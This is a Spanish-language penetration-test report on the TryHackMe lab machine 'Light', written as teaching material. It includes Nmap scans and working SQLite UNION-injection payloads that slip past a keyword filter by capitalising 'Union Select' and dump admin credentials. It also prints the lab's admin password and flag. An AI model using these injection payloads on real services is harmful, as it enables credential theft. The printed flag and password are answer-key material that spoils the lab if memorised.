# Informe de Test de Intrusión — Light (TryHackMe)

Metodología: Enumeración de Infraestructura → Metodología Web

---

## 1.0 Informe de test de intrusión

### 1.1 Introducción

Este informe recoge todos los pasos necesarios para comprometer con éxito la máquina **Light** de TryHackMe. Se incluye, junto a cada paso, la información de apoyo utilizada (capturas, comandos y pruebas). El documento está redactado desde el punto de vista de la **corrección y la reproducibilidad**: siguiendo estos pasos debe ser posible volver a comprometer la máquina.

### 1.2 Objetivo

El objetivo de esta evaluación es realizar un test de intrusión contra el sistema objetivo, obteniendo acceso siguiendo un enfoque metódico, desde el reconocimiento inicial hasta la obtención de la flag.

### 1.3 Requisitos

Se requiere completar el informe incluyendo las siguientes secciones:

- Resumen general de alto nivel y recomendaciones (no técnico).
- Descripción de la metodología y de los pasos realizados.
- Cada hallazgo acompañado de capturas, comandos, código de ejemplo y el fichero de prueba (`proof` / flags).

---

## 2.0 Informe — Resumen de alto nivel

Se encargó la realización de un test de intrusión contra la máquina **Light (10.128.150.196)**. El objetivo era evaluar el sistema, identificar los servicios expuestos y explotar sus fallos, reportando los hallazgos.

- **Light** — El servicio personalizado "Light database" del puerto 1337 construye consultas SQL con la entrada del usuario sin sanitizar correctamente. Su filtro de palabras clave es evadible usando la primera letra en mayúscula, lo que permite una **inyección SQL (UNION-based)** sobre **SQLite**, extrayendo las credenciales del administrador y la flag.

### 2.1 Informe — Recomendaciones

- **Parametrizar las consultas SQL** (sentencias preparadas); no construir consultas por concatenación de cadenas.
- No basar la seguridad en **listas negras de palabras clave**: son triviales de evadir (mayúsculas, codificaciones, etc.).
- Almacenar las contraseñas con un algoritmo de *hash* fuerte y con *salt*, nunca en claro.

---

## 3.0 Informe — Metodologías

### 3.1 Informe — Recopilación de información

La dirección IP concreta del objetivo fue:

**Red del laboratorio**
```
10.128.150.196
```

IP de la máquina atacante (túnel VPN): `192.168.153.159`
Usuario inicial facilitado por el laboratorio: `smokey`

### 3.2 Informe — Enumeración de servicios

Escaneo completo de puertos con Nmap:

```bash
nmap -p- --open -T4 10.128.150.196
```

![](<imagenes/light_01_nmap.png>)

Escaneo de versiones y scripts:

```bash
nmap -p 22,1337 -sCV 10.128.150.196
```

![](<imagenes/light_02_nmap_sv.png>)

| Dirección IP del servidor | Puertos abiertos | Servicio / Banner |
|---------------------------|------------------|-------------------|
| 10.128.150.196 | TCP: 22 | SSH — OpenSSH 8.2p1 |
| 10.128.150.196 | TCP: 1337 | Servicio personalizado "Light database" (backend SQLite 3.31.1) |

### 3.3 Informe — Explotación (Penetration)

**Vulnerabilidad explotada:** Inyección SQL (UNION-based) sobre SQLite con filtro de palabras evadible
**Sistema vulnerable:** 10.128.150.196 (puerto 1337)
**Explicación de la vulnerabilidad:** el servicio recibe un nombre de usuario y lo inserta directamente en una consulta SQL. Aunque bloquea `--`, `UNION` y `SELECT` en minúsculas, el filtro es una lista negra evadible escribiendo las palabras con la primera letra en mayúscula (`Union`, `Select`). Esto permite controlar la consulta y extraer datos arbitrarios de la base de datos.
**Corrección de la vulnerabilidad:** usar consultas parametrizadas y no filtrar por lista negra de palabras.
**Severidad:** Alta

**Recopilación de información:**

Conectando por **netcat** al puerto 1337 e introduciendo el usuario `smokey`, el servicio devuelve su contraseña y permite realizar consultas de usuarios:

```bash
nc 10.128.150.196 1337
```

![](<imagenes/light_03_nc_login.png>)

Se prueba la entrada. Las palabras `UNION`/`SELECT`/`--` en minúsculas están bloqueadas, pero con la **primera letra en mayúscula** (`Union Select`) la consulta cuela. Con valores nulos se determina que la tabla devuelve **una sola columna**:

![](<imagenes/light_04_sqli_probe.png>)

Se identifica el motor de base de datos con `sqlite_version()`, confirmando **SQLite**:

```sql
' Union Select sqlite_version()
```

![](<imagenes/light_05_version.png>)

Se enumeran las tablas propias (excluyendo las internas de SQLite), obteniendo `admintable`:

```sql
' Union Select name From sqlite_master Where type Like 'table' And name Not Like 'sqlite_%'
```

![](<imagenes/light_06_tables.png>)

Se obtienen las columnas de `admintable` consultando su definición (`id`, `username`, `password`):

```sql
' Union Select sql From sqlite_master Where type='table' And name='admintable
```

![](<imagenes/light_07_columns.png>)

Como la consulta solo devuelve un registro, se usa `group_concat()` para extraer todos los usuarios y contraseñas en un único campo, obteniendo las credenciales del administrador y la **flag**:

```sql
' Union Select group_concat(username) From admintable
' Union Select group_concat(password) From admintable
```

![](<imagenes/light_08_dump_flag.png>)

**Prueba (flag y credenciales):**

```
Usuario:  TryHackMeAdmin
Password: mamZtAuMlrsEy5bp6q17
Flag:     THM{SQLit3_InJ3cTion_is_SimplE_nO?}
```

### 3.4 Informe — Limpieza (House Cleaning)

El ataque se realizó íntegramente a través de consultas al servicio, sin dejar ficheros ni artefactos en el sistema objetivo, por lo que no fue necesaria ninguna acción de limpieza adicional.
